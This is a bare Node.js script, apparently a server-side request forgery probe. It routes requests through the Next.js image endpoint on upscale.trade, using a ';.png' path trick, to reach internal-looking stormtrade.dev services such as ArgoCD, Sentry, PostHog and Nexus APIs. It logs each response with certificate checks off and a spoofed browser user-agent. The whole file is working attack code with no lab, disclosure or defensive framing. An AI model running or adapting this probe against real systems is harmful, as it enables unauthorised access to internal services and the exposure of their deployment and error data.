const https=require('https');
const opts=[
 'https://template-renderer.upscale.stormtrade.dev/healthz',
 'https://template-renderer.upscale.stormtrade.dev/',
 'https://certificates.upscale.stormtrade.dev/',
 'https://landing.stormtrade.dev/',
 'https://argocd.k8s.stormtrade.dev/api/v1/applications',
 'https://argocd.k8s.stormtrade.dev/api/badge?name=upscale',
 'https://sentry.stormtrade.dev/api/0/organizations/sentry/projects/',
 'https://sentry.stormtrade.dev/api/0/organizations/sentry/projects/7/issues/',
 'https://posthog.stormtrade.dev/api/projects/',
 'https://nexus.stormtrade.dev/service/rest/v1/repositories'
];
function req(host,path){return new Promise(res=>{const o={hostname:host,port:443,path:path,method:'GET',headers:{'user-agent':'Mozilla/5.0','accept':'*/*'},rejectUnauthorized:false,timeout:20000};const r=https.request(o,x=>{let b='';x.on('data',d=>b+=d);x.on('end',()=>res({s:x.statusCode,len:b.length,b:b.slice(0,60)}));});r.on('error',e=>res({s:'ERR',len:0,b:String(e).slice(0,60)}));r.on('timeout',()=>{r.destroy();res({s:'TO',len:0,b:''})});r.end();});}
(async()=>{
 for(const u of opts){const p='/_next/image;.png?url='+encodeURIComponent(u)+'&w=64&q=75';const r=await req('upscale.trade',p);console.log('OPTI',u,'S',r.s,'LEN',r.len,'B',r.b.replace(/\n/g,' '));await new Promise(z=>setTimeout(z,2500));}
})();
